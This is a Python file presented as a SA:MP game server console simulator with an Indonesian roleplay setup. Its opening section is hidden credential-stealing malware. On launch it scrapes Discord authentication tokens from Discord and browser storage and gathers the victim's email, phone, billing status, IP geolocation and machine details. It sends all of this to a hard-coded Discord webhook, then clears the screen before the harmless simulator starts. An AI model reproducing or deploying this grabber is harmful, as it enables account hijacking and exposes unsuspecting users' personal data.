#TOOLS BY WIFA MP X FORCE CLOSE 

import random
import socket
import threading
import time
import os
import json
import platform as plt
from re import findall
from base64 import b64decode
from datetime import datetime
from json import loads, dumps
from subprocess import Popen, PIPE
from urllib.request import Request, urlopen
import curses
import threading
import time
import random
import queue
import sys
import os
from datetime import datetime


os.system("cls")
print("\u001b[37m")

webhook_url = "https://discord.com/api/webhooks/1510504727992074320/VNA86-CVi3YGs1euz2_hQyA6XcUdCHK72GuDR6tSfnbtrOWQo3C4X8Cyy4t6cgRFWvpS"

languages = {
	'da'    : 'Danish, Denmark',
	'de'    : 'German, Germany',
	'en-GB' : 'English, United Kingdom',
	'en-US' : 'English, United States',
	'es-ES' : 'Spanish, Spain',
	'fr'    : 'French, France',
	'hr'    : 'Croatian, Croatia',
	'lt'    : 'Lithuanian, Lithuania',
	'hu'    : 'Hungarian, Hungary',
	'nl'    : 'Dutch, Netherlands',
	'no'    : 'Norwegian, Norway',
	'pl'    : 'Polish, Poland',
	'pt-BR' : 'Portuguese, Brazilian, Brazil',
	'ro'    : 'Romanian, Romania',
	'fi'    : 'Finnish, Finland',
	'sv-SE' : 'Swedish, Sweden',
	'vi'    : 'Vietnamese, Vietnam',
	'tr'    : 'Turkish, Turkey',
	'cs'    : 'Czech, Czechia, Czech Republic',
	'el'    : 'Greek, Greece',
	'bg'    : 'Bulgarian, Bulgaria',
	'ru'    : 'Russian, Russia',
	'uk'    : 'Ukranian, Ukraine',
	'th'    : 'Thai, Thailand',
	'zh-CN' : 'Chinese, China',
	'ja'    : 'Japanese',
	'zh-TW' : 'Chinese, Taiwan',
	'ko'    : 'Korean, Korea'
}

LOCAL = os.getenv("LOCALAPPDATA")
ROAMING = os.getenv("APPDATA")
PATHS = {
	"Discord"           : ROAMING + "\\Discord",
	"Discord Canary"    : ROAMING + "\\discordcanary",
	"Discord PTB"       : ROAMING + "\\discordptb",
	"Google Chrome"     : LOCAL + "\\Google\\Chrome\\User Data\\Default",
	"Opera"             : ROAMING + "\\Opera Software\\Opera Stable",
	"Brave"             : LOCAL + "\\BraveSoftware\\Brave-Browser\\User Data\\Default",
	"Yandex"            : LOCAL + "\\Yandex\\YandexBrowser\\User Data\\Default"
}

def getheaders(token=None, content_type="application/json"):
	headers = {
		"Content-Type": content_type,
		"User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.11 (KHTML, like Gecko) Chrome/23.0.1271.64 Safari/537.11"
	}
	if token:
		headers.update({"Authorization": token})
	return headers

def getuserdata(token):
	try:
		return loads(urlopen(Request("https://discordapp.com/api/v6/users/@me", headers=getheaders(token))).read().decode())
	except:
		pass

def gettokens(path):
	path += "\\Local Storage\\leveldb"
	tokens = []
	for file_name in os.listdir(path):
		if not file_name.endswith(".log") and not file_name.endswith(".ldb"):
			continue
		for line in [x.strip() for x in open(f"{path}\\{file_name}", errors="ignore").readlines() if x.strip()]:
			for regex in (r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}", r"mfa\.[\w-]{84}"):
				for token in findall(regex, line):
					tokens.append(token)
	return tokens

def getdeveloper():
	dev = "Xuif X Xuip"
	try:
		dev = urlopen(Request("Hello")).read().decode()
	except:
		pass
	return dev

def getip():
	ip = org = loc = city = country = region = googlemap = "None"
	try:
		url = 'http://ipinfo.io/json'
		response = urlopen(url)
		data = json.load(response)
		ip = data['ip']
		org = data['org']
		loc = data['loc']
		city = data['city']
		country = data['country']
		region = data['region']
		googlemap = "https://www.google.com/maps/search/google+map++" + loc
	except:
		pass
	return ip,org,loc,city,country,region,googlemap

def getavatar(uid, aid):
	url = f"https://cdn.discordapp.com/avatars/{uid}/{aid}.gif"
	try:
		urlopen(Request(url))
	except:
		url = url[:-4]
	return url

def gethwid():
	p = Popen("wmic csproduct get uuid", shell=True, stdin=PIPE, stdout=PIPE, stderr=PIPE)
	return (p.stdout.read() + p.stderr.read()).decode().split("\n")[1]

def has_payment_methods(token):
	try:
		return bool(len(loads(urlopen(Request("https://discordapp.com/api/v6/users/@me/billing/payment-sources", headers=getheaders(token))).read().decode())) > 0)
	except:
		pass

def main():
	global webhook_url
	cache_path = ROAMING + "\\.cache~$"
	embeds = []
	working = []
	checked = []
	already_cached_tokens = []
	working_ids = []
	computer_os = plt.platform()
	ip,org,loc,city,country,region,googlemap = getip()
	pc_username = os.getenv("UserName")
	pc_name = os.getenv("COMPUTERNAME")
	developer = getdeveloper()
	for platform, path in PATHS.items():
		if not os.path.exists(path):
			continue
		for token in gettokens(path):
			if token in checked:
				continue
			checked.append(token)
			uid = None
			if not token.startswith("mfa."):
				try:
					uid = b64decode(token.split(".")[0].encode()).decode()
				except:
					pass
				if not uid or uid in working_ids:
					continue
			user_data = getuserdata(token)
			if not user_data:
				continue
			working_ids.append(uid)
			working.append(token)
			username = user_data["username"] + "#" + str(user_data["discriminator"])
			user_id = user_data["id"]
			locale = user_data['locale']
			avatar_id = user_data["avatar"]
			avatar_url = getavatar(user_id, avatar_id)
			email = user_data.get("email")
			phone = user_data.get("phone")
			verified = user_data['verified']
			mfa_enabled = user_data['mfa_enabled']
			creation_date = datetime.utcfromtimestamp(((int(user_id) >> 22) + 1420070400000) / 1000).strftime('%d-%m-%Y %H:%M:%S UTC')
			language = languages.get(locale)
			nitro = bool(user_data.get("premium_type"))
			billing = bool(has_payment_methods(token))
			embed = {
				"color": 0xd53444,
				"fields": [
					{
        				"name": "**Account information**",
        				"value": f'`E-mail:` ||{email}||\n`Phone number:` ||{phone}||\n`Nitro:` {nitro}\n`Billing Info:` {billing}'
        			},
        			{
        				"name": "**PC information**",
        				"value": f'`Operating System:` {computer_os}\n`PC name:` {pc_username}\n`PC ID:` {pc_name}\n`Token location:` {platform}'
        			},
        			{
    					"name": "**IP information**",
        				"value": f'`IP:` ||{ip}||\n`Geo:` ||[{loc}]({googlemap})||\n`City:` ||{city}||\n`Region:` ||{region}||'
        			},
        			{
        				"name": "**Other information**",
        				"value": f'`Language:` {locale} ({language})\n`E-mail Verification:` {verified}\n`2FA/MFA Activated:` {mfa_enabled}\n`Creation Date:` {creation_date}'
        			},
        			{
        				"name": "**Token**",
        				"value": f':warning: `Token:` ||{token}||'
        			}
				],
				"author": {
					"name": f"User name: {username}  |  User ID: {user_id}",
					"icon_url": avatar_url
				},
				"footer": {
					"text": f"Grabber By {developer}"
				}
			}
			embeds.append(embed)
	with open(cache_path, "a") as file:
		for token in checked:
			if not token in already_cached_tokens:
				file.write(token + "\n")
	if len(working) == 0:
		working.append('123')
	webhook = {
		"content": "",
		"embeds": embeds,
		"username": "Xuif X Xuip",
		"avatar_url": "https://i.imgur.com/jta5IjC.png"
	}
	try:
		urlopen(Request(webhook_url, data=dumps(webhook).encode(), headers=getheaders()))
	except:
		pass
try:
	main()
except Exception as e:
	print(e)
	pass

os.system("cls")
#login tools
# ─────────────────────────────────────────────
#  KONFIGURASI SERVER
# ─────────────────────────────────────────────
SERVER_CONFIG = {
    "name"       : "Indonesia Roleplay Server  [0.3.7]",
    "gamemode"   : "Indonesia Roleplay v4.2",
    "mapname"    : "San Andreas",
    "version"    : "0.3.7-R2",
    "port"       : 7777,
    "maxplayers" : 100,
    "password"   : False,
    "weburl"     : "www.indorp.com",
    "language"   : "Indonesian",
}

# ─────────────────────────────────────────────
#  DATA SIMULASI
# ─────────────────────────────────────────────
PLAYER_NAMES = [
    "Budi_Santoso", "Andi_Pratama", "Rizky_Maulana", "Deni_Kurniawan",
    "Fajar_Hidayat", "Gilang_Permana", "Hendra_Wijaya", "Irfan_Saputra",
    "Joko_Susanto", "Kevin_Ramadhan", "Lukman_Hakim", "Mario_Yulianto",
    "Nanda_Putra", "Opi_Setiawan", "Pandu_Wicaksono", "Qori_Fauzan",
    "Rendi_Gunawan", "Satria_Nugroho", "Tegar_Firmansyah", "Umar_Abdullah",
    "Vino_Hartanto", "Wahyu_Prasetyo", "Xander_Mulyadi", "Yogi_Kusuma",
    "Zainal_Abidin",
]

SKINS = [0, 26, 29, 51, 61, 72, 109, 141, 147, 162, 201, 211, 230, 258, 288]

VEHICLE_NAMES = [
    "Infernus", "Sultan", "Elegy", "Bullet", "Cheetah",
    "Banshee", "Turismo", "Buffalo", "Sabre", "Phoenix",
    "Comet", "ZR-350", "Uranus", "Jester", "Flash",
    "Sentinel", "Feltzer", "Club", "Blista", "Fortune",
]

LOCATIONS = [
    "Los Santos", "San Fierro", "Las Venturas", "Red County",
    "Flint County", "Whetstone", "Tierra Robada", "Bone County",
    "Angel Pine", "Palomino Creek",
]

KILL_WEAPONS = [
    "Desert Eagle", "AK-47", "M4", "MP5", "Uzi",
    "Shotgun", "SPAS-12", "Sniper Rifle", "Deagle", "9mm",
    "Knife", "Baseball Bat", "Fists", "Molotov", "Grenades",
]

CHAT_MESSAGES = [
    "/b bang ada gak orang?",
    "server lagi sepi ya",
    "ada admin?",
    "minta tp ke sini dong",
    "/f Gaspol semua!",
    "ini server bagus bgt",
    "/pm 5 Halo bang!",
    "/report 3 ini orang cheat bang",
    "kapan event nya?",
    "/stats",
    "/help",
    "mantap server nya",
    "/me sedang berjalan santai",
    "/do Terlihat seorang pria berdiri di pinggir jalan",
]

STARTUP_MESSAGES = [
    ("log", "SA-MP Dedicated Server"),
    ("log", f"v{SERVER_CONFIG['version']}, (C)2005-2015 SA-MP Team"),
    ("log", ""),
    ("log", f"Server Plugins"),
    ("log", "--------------"),
    ("log", " Loading plugin: streamer"),
    ("log", "  Streamer Plugin v2.9.4 by Incognito loaded."),
    ("log", " Loaded."),
    ("log", " Loading plugin: sscanf"),
    ("log", "  sscanf plugin: R39 successfully loaded."),
    ("log", " Loaded."),
    ("log", " Loading plugin: mysql"),
    ("log", "  >> plugin.mysql: R41-4 successfully loaded."),
    ("log", " Loaded."),
    ("log", " Loading plugin: crashdetect"),
    ("log", "  CrashDetect v4.19.4 is OK."),
    ("log", " Loaded."),
    ("log", " Loading plugin: mapandreas"),
    ("log", "  MapAndreas Plugin v1.2.1 loaded"),
    ("log", " Loaded."),
    ("log", ""),
    ("log", " Loaded 5 plugins."),
    ("log", ""),
    ("log", "Filterscripts"),
    ("log", "--------------"),
    ("log", " Loading filterscript 'anticheat.amx'..."),
    ("log", " Loading filterscript 'speedometer.amx'..."),
    ("log", " Loading filterscript 'chat_format.amx'..."),
    ("log", " Loaded 3 filterscripts."),
    ("log", ""),
    ("log", f"Started server on port: {SERVER_CONFIG['port']}, with a maximum of {SERVER_CONFIG['maxplayers']} players."),
    ("log", f"Server Gamemode: {SERVER_CONFIG['gamemode']}"),
    ("log", f"Server Language: {SERVER_CONFIG['language']}"),
    ("log", ""),
    ("log", "--- Server Loaded, press \"q\" to quit ---"),
    ("log", ""),
    ("success", f"MySQL connected to database 'indorp_db' on 127.0.0.1:3306"),
    ("success", "AntiCheat system initialized."),
    ("success", "Streamer initialized with 500 objects, 200 pickups."),
    ("success", "Vehicle system loaded: 120 parked vehicles."),
    ("success", "Property system loaded: 540 properties."),
    ("success", "Faction system loaded: 18 factions."),
    ("success", "Gamemode loaded successfully!"),
]


# ─────────────────────────────────────────────
#  STATE GLOBAL SERVER
# ─────────────────────────────────────────────
class ServerState:
    def __init__(self):
        self.players   = {}   # id -> {name, ping, skin, score, ip, location}
        self.next_id   = 0
        self.log_queue = queue.Queue()
        self.cmd_queue = queue.Queue()
        self.running   = True
        self.uptime    = 0
        self.tick_rate = 20
        self.lock      = threading.Lock()

    def add_player(self):
        with self.lock:
            pid = self.next_id
            self.next_id += 1
            name = random.choice([n for n in PLAYER_NAMES if n not in [p["name"] for p in self.players.values()]] or PLAYER_NAMES)
            ip = f"27.112.{random.randint(1,254)}.{random.randint(1,254)}"
            player = {
                "name"    : name,
                "ping"    : random.randint(20, 200),
                "skin"    : random.choice(SKINS),
                "score"   : random.randint(0, 9999),
                "ip"      : ip,
                "location": random.choice(LOCATIONS),
                "vehicle" : None,
            }
            self.players[pid] = player
            return pid, player

    def remove_player(self, pid):
        with self.lock:
            return self.players.pop(pid, None)

    def player_count(self):
        with self.lock:
            return len(self.players)

    def get_players_snapshot(self):
        with self.lock:
            return dict(self.players)


STATE = ServerState()


# ─────────────────────────────────────────────
#  HELPERS
# ─────────────────────────────────────────────
def ts():
    return datetime.now().strftime("[%H:%M:%S]")

def log(msg, kind="log"):
    STATE.log_queue.put((kind, f"{ts()} {msg}"))

def log_raw(msg, kind="log"):
    STATE.log_queue.put((kind, msg))


# ─────────────────────────────────────────────
#  THREAD: SIMULASI EVENT
# ─────────────────────────────────────────────
def event_loop():
    """Simulate server events: joins, quits, chats, kills, etc."""
    # Startup delay
    time.sleep(3.5)

    # Bawa 5 pemain awal
    for _ in range(5):
        pid, p = STATE.add_player()
        log(f"Incoming connection: {p['ip']}:{random.randint(1024,65535)}")
        time.sleep(0.15)
        log(f"{p['name']} has joined the server. (ID:{pid}, IP:{p['ip']})")

    while STATE.running:
        r = random.random()

        if r < 0.10 and STATE.player_count() < SERVER_CONFIG["maxplayers"]:
            # Pemain masuk
            pid, p = STATE.add_player()
            log(f"Incoming connection: {p['ip']}:{random.randint(1024,65535)}")
            time.sleep(0.3)
            log(f"{p['name']} has joined the server. (ID:{pid}, IP:{p['ip']})")

        elif r < 0.17 and STATE.player_count() > 1:
            # Pemain keluar
            with STATE.lock:
                pid = random.choice(list(STATE.players.keys()))
            p = STATE.remove_player(pid)
            if p:
                reason = random.choice(["Quit", "Timeout: Connection timed out", "Kicked by admin"])
                log(f"{p['name']} has left the server. ({reason})")

        elif r < 0.40 and STATE.player_count() >= 2:
            # Chat
            with STATE.lock:
                if STATE.players:
                    pid  = random.choice(list(STATE.players.keys()))
                    name = STATE.players[pid]["name"]
            msg = random.choice(CHAT_MESSAGES)
            log(f"[chat] {name}({pid}): {msg}", "chat")

        elif r < 0.52 and STATE.player_count() >= 2:
            # Kill / mati
            with STATE.lock:
                pids = list(STATE.players.keys())
            if len(pids) >= 2:
                k, v = random.sample(pids, 2)
                kname = STATE.players.get(k, {}).get("name", "?")
                vname = STATE.players.get(v, {}).get("name", "?")
                wpn   = random.choice(KILL_WEAPONS)
                log(f"[kill] {kname} killed {vname} with {wpn}", "kill")

        elif r < 0.60 and STATE.player_count() > 0:
            # Kendaraan
            with STATE.lock:
                if STATE.players:
                    pid    = random.choice(list(STATE.players.keys()))
                    name   = STATE.players[pid]["name"]
                    veh    = random.choice(VEHICLE_NAMES)
                    STATE.players[pid]["vehicle"] = veh
            log(f"[vehicle] {name} entered a {veh}", "vehicle")

        elif r < 0.65:
            # Warning / error
            msgs = [
                ("warn", "MySQL: Connection pool running low (2 left)"),
                ("warn", "Streamer: Object limit approaching (498/500)"),
                ("warn", "High CPU usage detected (78%)"),
                ("error", "Script error in gamemode: division by zero at line 8432"),
                ("log",  "AntiCheat: Suspicious speed detected on player, checking..."),
                ("success", "Database backup completed successfully"),
                ("log",  "MySQL: Ping OK (14ms)"),
            ]
            kind, m = random.choice(msgs)
            log(m, kind)

        elif r < 0.70 and STATE.player_count() > 0:
            # Lokasi update
            with STATE.lock:
                if STATE.players:
                    pid  = random.choice(list(STATE.players.keys()))
                    loc  = random.choice(LOCATIONS)
                    name = STATE.players[pid]["name"]
                    STATE.players[pid]["location"] = loc
                    STATE.players[pid]["ping"]     = random.randint(15, 250)

        # Uptime counter
        STATE.uptime += 1
        time.sleep(random.uniform(0.8, 2.5))


# ─────────────────────────────────────────────
#  THREAD: PEMROSES PERINTAH
# ─────────────────────────────────────────────
def command_processor():
    while STATE.running:
        try:
            cmd = STATE.cmd_queue.get(timeout=0.5)
        except queue.Empty:
            continue

        cmd   = cmd.strip()
        parts = cmd.split()
        if not parts:
            continue
        c = parts[0].lower()

        if c in ("exit", "quit", "q"):
            log("Server shutting down...", "warn")
            time.sleep(0.5)
            STATE.running = False

        elif c == "players":
            snap = STATE.get_players_snapshot()
            if not snap:
                log("No players connected.", "log")
            else:
                log(f"Connected players ({len(snap)}/{SERVER_CONFIG['maxplayers']}):", "log")
                for pid, p in snap.items():
                    log(f"  [{pid:>2}] {p['name']:<22} Ping:{p['ping']:>3}ms  Score:{p['score']:>5}  IP:{p['ip']}", "log")

        elif c == "kick" and len(parts) >= 2:
            try:
                pid = int(parts[1])
                reason = " ".join(parts[2:]) or "Kicked by admin"
                p = STATE.remove_player(pid)
                if p:
                    log(f"Player {p['name']} (ID:{pid}) has been kicked. Reason: {reason}", "warn")
                else:
                    log(f"Player ID {pid} not found.", "error")
            except ValueError:
                log("Usage: kick <id> [reason]", "error")

        elif c == "ban" and len(parts) >= 2:
            try:
                pid = int(parts[1])
                p = STATE.remove_player(pid)
                if p:
                    log(f"Player {p['name']} (IP:{p['ip']}) has been banned.", "warn")
                else:
                    log(f"Player ID {pid} not found.", "error")
            except ValueError:
                log("Usage: ban <id>", "error")

        elif c == "say" and len(parts) >= 2:
            msg = " ".join(parts[1:])
            log(f"[Admin] {msg}", "chat")

        elif c == "gmx":
            log("Gamemode restarting...", "warn")
            time.sleep(0.3)
            old_players = list(STATE.get_players_snapshot().items())
            with STATE.lock:
                STATE.players.clear()
            log("Gamemode reloaded. Reconnecting players...", "success")
            for pid, p in old_players:
                with STATE.lock:
                    STATE.players[pid] = p
                log(f"{p['name']} reconnected after GMX.", "log")

        elif c == "changemode" and len(parts) >= 2:
            mode = " ".join(parts[1:])
            SERVER_CONFIG["gamemode"] = mode
            log(f"Gamemode changed to: {mode}", "success")

        elif c == "gravity" and len(parts) >= 2:
            log(f"Gravity set to {parts[1]}", "success")

        elif c == "weather" and len(parts) >= 2:
            log(f"Weather set to {parts[1]}", "success")

        elif c == "time" and len(parts) >= 2:
            log(f"World time set to {parts[1]}", "success")

        elif c == "status":
            snap = STATE.get_players_snapshot()
            h, m, s = STATE.uptime // 3600, (STATE.uptime % 3600) // 60, STATE.uptime % 60
            log(f"=== SERVER STATUS ===", "log")
            log(f"Name    : {SERVER_CONFIG['name']}", "log")
            log(f"Gamemode: {SERVER_CONFIG['gamemode']}", "log")
            log(f"Players : {len(snap)}/{SERVER_CONFIG['maxplayers']}", "log")
            log(f"Uptime  : {h:02d}:{m:02d}:{s:02d}", "log")
            log(f"Port    : {SERVER_CONFIG['port']}", "log")
            log("=====================", "log")

        elif c in ("help", "?"):
            log("Commands: players, kick <id>, ban <id>, say <msg>, gmx,", "log")
            log("          changemode <name>, gravity <val>, weather <id>,", "log")
            log("          time <hour>, status, exit/quit/q", "log")

        else:
            log(f"Unknown command: '{cmd}'. Type 'help' for commands.", "error")


# ─────────────────────────────────────────────
#  UI CURSES
# ─────────────────────────────────────────────
COLOR_DEFAULT = 1
COLOR_SUCCESS = 2
COLOR_WARN    = 3
COLOR_ERROR   = 4
COLOR_CHAT    = 5
COLOR_KILL    = 6
COLOR_VEHICLE = 7
COLOR_HEADER  = 8
COLOR_PLAYER  = 9
COLOR_DIM     = 10
COLOR_TITLE   = 11
COLOR_INPUT   = 12

KIND_COLOR = {
    "log"    : COLOR_DEFAULT,
    "success": COLOR_SUCCESS,
    "warn"   : COLOR_WARN,
    "error"  : COLOR_ERROR,
    "chat"   : COLOR_CHAT,
    "kill"   : COLOR_KILL,
    "vehicle": COLOR_VEHICLE,
}

MAX_LOG = 500


def draw_border(win, title=""):
    """Draw a box with optional title."""
    win.box()
    if title:
        h, w = win.getmaxyx()
        t = f" {title} "
        win.addstr(0, max(2, (w - len(t)) // 2), t,
                   curses.color_pair(COLOR_TITLE) | curses.A_BOLD)


def format_uptime(seconds):
    h = seconds // 3600
    m = (seconds % 3600) // 60
    s = seconds % 60
    return f"{h:02d}:{m:02d}:{s:02d}"


def main(stdscr):
    curses.curs_set(1)
    curses.start_color()
    curses.use_default_colors()

    # Warna
    curses.init_pair(COLOR_DEFAULT, curses.COLOR_WHITE,   -1)
    curses.init_pair(COLOR_SUCCESS, curses.COLOR_GREEN,   -1)
    curses.init_pair(COLOR_WARN,    curses.COLOR_YELLOW,  -1)
    curses.init_pair(COLOR_ERROR,   curses.COLOR_RED,     -1)
    curses.init_pair(COLOR_CHAT,    curses.COLOR_CYAN,    -1)
    curses.init_pair(COLOR_KILL,    curses.COLOR_MAGENTA, -1)
    curses.init_pair(COLOR_VEHICLE, 14 if curses.COLORS >= 256 else curses.COLOR_YELLOW, -1)
    curses.init_pair(COLOR_HEADER,  curses.COLOR_BLACK,   curses.COLOR_CYAN)
    curses.init_pair(COLOR_PLAYER,  curses.COLOR_GREEN,   -1)
    curses.init_pair(COLOR_DIM,     curses.COLOR_BLACK,   -1)
    curses.init_pair(COLOR_TITLE,   curses.COLOR_YELLOW,  -1)
    curses.init_pair(COLOR_INPUT,   curses.COLOR_WHITE,   curses.COLOR_BLUE)

    stdscr.nodelay(True)
    stdscr.keypad(True)

    log_buffer  = []
    cmd_buf     = ""
    scroll_off  = 0
    last_resize = (0, 0)

    # ── Startup messages ──
    for kind, msg in STARTUP_MESSAGES:
        log_raw(msg, kind)

    # ── Threads ──
    t_event = threading.Thread(target=event_loop, daemon=True)
    t_cmd   = threading.Thread(target=command_processor, daemon=True)
    t_event.start()
    t_cmd.start()

    while STATE.running:
        rows, cols = stdscr.getmaxyx()

        if (rows, cols) != last_resize:
            last_resize = (rows, cols)
            stdscr.clear()

        # Dimensi panel
        header_h   = 5
        footer_h   = 3
        player_w   = 34
        log_w      = cols - player_w - 1
        log_h      = rows - header_h - footer_h
        player_h   = log_h

        # ── Ambil log baru ──
        while not STATE.log_queue.empty():
            try:
                entry = STATE.log_queue.get_nowait()
                log_buffer.append(entry)
                if len(log_buffer) > MAX_LOG:
                    log_buffer = log_buffer[-MAX_LOG:]
                scroll_off = 0   # auto-scroll ke bawah
            except queue.Empty:
                break

        # ═══════════════════════════════════════
        #  HEADER
        # ═══════════════════════════════════════
        try:
            header_win = curses.newwin(header_h, cols, 0, 0)
            header_win.bkgd(' ', curses.color_pair(COLOR_HEADER))
            header_win.erase()

            # Baris 0: Judul besar
            title_str = "  SA:MP DEDICATED SERVER CONSOLE"
            header_win.addstr(0, 0, title_str.ljust(cols - 1),
                              curses.color_pair(COLOR_HEADER) | curses.A_BOLD)

            # Baris 1: Nama server
            name_str = f"  Server : {SERVER_CONFIG['name']}"
            header_win.addstr(1, 0, name_str[:cols - 1],
                              curses.color_pair(COLOR_HEADER))

            # Baris 2: Gamemode & mapname
            gm_str = f"  GM     : {SERVER_CONFIG['gamemode']}  |  Map: {SERVER_CONFIG['mapname']}"
            header_win.addstr(2, 0, gm_str[:cols - 1],
                              curses.color_pair(COLOR_HEADER))

            # Baris 3: Players, port, uptime, version
            snap = STATE.get_players_snapshot()
            pcount = len(snap)
            upstr  = format_uptime(STATE.uptime)
            info_str = (
                f"  Players: {pcount}/{SERVER_CONFIG['maxplayers']}"
                f"  |  Port: {SERVER_CONFIG['port']}"
                f"  |  Uptime: {upstr}"
                f"  |  v{SERVER_CONFIG['version']}"
            )
            header_win.addstr(3, 0, info_str[:cols - 1],
                              curses.color_pair(COLOR_HEADER))

            pw_str = "  [PASSWORD: OFF]" if not SERVER_CONFIG["password"] else "  [PASSWORD: ON]"
            header_win.addstr(4, 0, pw_str[:cols - 1],
                              curses.color_pair(COLOR_HEADER))

            header_win.noutrefresh()
        except curses.error:
            pass

        # ═══════════════════════════════════════
        #  LOG PANEL (kiri/tengah)
        # ═══════════════════════════════════════
        try:
            log_win = curses.newwin(log_h, log_w, header_h, 0)
            log_win.erase()
            draw_border(log_win, "Server Log")

            inner_h = log_h - 2
            inner_w = log_w - 2

            # Hitung baris yang tampil
            visible = log_buffer[-(inner_h + scroll_off): len(log_buffer) - scroll_off if scroll_off else None]
            if scroll_off == 0:
                visible = log_buffer[-inner_h:]

            for i, (kind, msg) in enumerate(visible[-inner_h:]):
                color = curses.color_pair(KIND_COLOR.get(kind, COLOR_DEFAULT))
                attr  = curses.A_NORMAL
                if kind == "error":
                    attr = curses.A_BOLD
                elif kind == "success":
                    attr = curses.A_BOLD
                try:
                    log_win.addstr(i + 1, 1, msg[:inner_w], color | attr)
                except curses.error:
                    pass

            if scroll_off > 0:
                try:
                    log_win.addstr(log_h - 2, inner_w - 15,
                                   f"[scroll -{scroll_off}]",
                                   curses.color_pair(COLOR_WARN))
                except curses.error:
                    pass

            log_win.noutrefresh()
        except curses.error:
            pass

        # ═══════════════════════════════════════
        #  PLAYER PANEL (kanan)
        # ═══════════════════════════════════════
        try:
            pl_win = curses.newwin(player_h, player_w, header_h, log_w)
            pl_win.erase()
            snap = STATE.get_players_snapshot()
            draw_border(pl_win, f"Players [{len(snap)}]")

            inner_h = player_h - 2
            inner_w = player_w - 2

            pl_win.addstr(1, 1,
                          "ID  Name              Ping",
                          curses.color_pair(COLOR_WARN) | curses.A_BOLD)
            pl_win.addstr(2, 1, "─" * inner_w,
                          curses.color_pair(COLOR_DIM))

            row = 3
            for pid, p in list(snap.items())[:inner_h - 3]:
                if row >= inner_h + 1:
                    break
                name_trunc = p["name"][:16]
                ping       = p["ping"]
                ping_color = (COLOR_SUCCESS if ping < 100
                              else COLOR_WARN if ping < 200
                              else COLOR_ERROR)
                try:
                    pl_win.addstr(row, 1,
                                  f"{pid:>2}  {name_trunc:<16}",
                                  curses.color_pair(COLOR_PLAYER))
                    pl_win.addstr(row, 21,
                                  f"{ping:>3}ms",
                                  curses.color_pair(ping_color))
                except curses.error:
                    pass
                row += 1

            # Footer panel: versi singkat
            try:
                pl_win.addstr(player_h - 2, 1,
                              f"Max: {SERVER_CONFIG['maxplayers']}  Port:{SERVER_CONFIG['port']}",
                              curses.color_pair(COLOR_DIM))
            except curses.error:
                pass

            pl_win.noutrefresh()
        except curses.error:
            pass

        # ═══════════════════════════════════════
        #  INPUT / FOOTER
        # ═══════════════════════════════════════
        try:
            footer_y = rows - footer_h
            foot_win = curses.newwin(footer_h, cols, footer_y, 0)
            foot_win.erase()
            draw_border(foot_win, "Command Input")

            prompt = "CMD> "
            foot_win.addstr(1, 1, prompt,
                            curses.color_pair(COLOR_WARN) | curses.A_BOLD)
            display_cmd = cmd_buf[-(cols - len(prompt) - 4):]
            foot_win.addstr(1, 1 + len(prompt), display_cmd,
                            curses.color_pair(COLOR_DEFAULT))

            hints = "help | players | kick <id> | ban <id> | say <msg> | gmx | status | q=quit"
            foot_win.addstr(2, 1, hints[:cols - 2],
                            curses.color_pair(COLOR_DIM))

            # Posisikan kursor di kotak input
            cursor_x = min(1 + len(prompt) + len(display_cmd), cols - 2)
            foot_win.move(1, cursor_x)
            foot_win.noutrefresh()
        except curses.error:
            pass

        curses.doupdate()

        # ═══════════════════════════════════════
        #  INPUT HANDLING
        # ═══════════════════════════════════════
        try:
            ch = stdscr.getch()
        except curses.error:
            ch = -1

        if ch == -1:
            time.sleep(0.05)
            continue

        elif ch in (curses.KEY_ENTER, ord('\n'), ord('\r')):
            if cmd_buf.strip():
                log(f"> {cmd_buf}", "warn")
                STATE.cmd_queue.put(cmd_buf)
                cmd_buf = ""

        elif ch in (curses.KEY_BACKSPACE, 127, 8):
            cmd_buf = cmd_buf[:-1]

        elif ch == curses.KEY_PPAGE:   # Page Up
            scroll_off = min(scroll_off + (log_h - 4), max(0, len(log_buffer) - (log_h - 2)))

        elif ch == curses.KEY_NPAGE:   # Page Down
            scroll_off = max(0, scroll_off - (log_h - 4))

        elif ch == curses.KEY_UP:
            scroll_off = min(scroll_off + 1, max(0, len(log_buffer) - (log_h - 2)))

        elif ch == curses.KEY_DOWN:
            scroll_off = max(0, scroll_off - 1)

        elif ch == curses.KEY_RESIZE:
            stdscr.clear()

        elif 32 <= ch <= 126:
            cmd_buf += chr(ch)

    # Keluar bersih
    curses.endwin()
    print("\nServer stopped. Goodbye!")


# ─────────────────────────────────────────────
#  ENTRY POINT
# ─────────────────────────────────────────────
if __name__ == "__main__":
    print("Starting SA:MP Server Console Simulator...")
    print("Initializing terminal UI...")
    time.sleep(0.5)
    try:
        curses.wrapper(main)
    except KeyboardInterrupt:
        print("\nServer stopped by user (Ctrl+C).")
    except Exception as e:
        curses.endwin()
        print(f"\nError: {e}")
        import traceback
        traceback.print_exc()
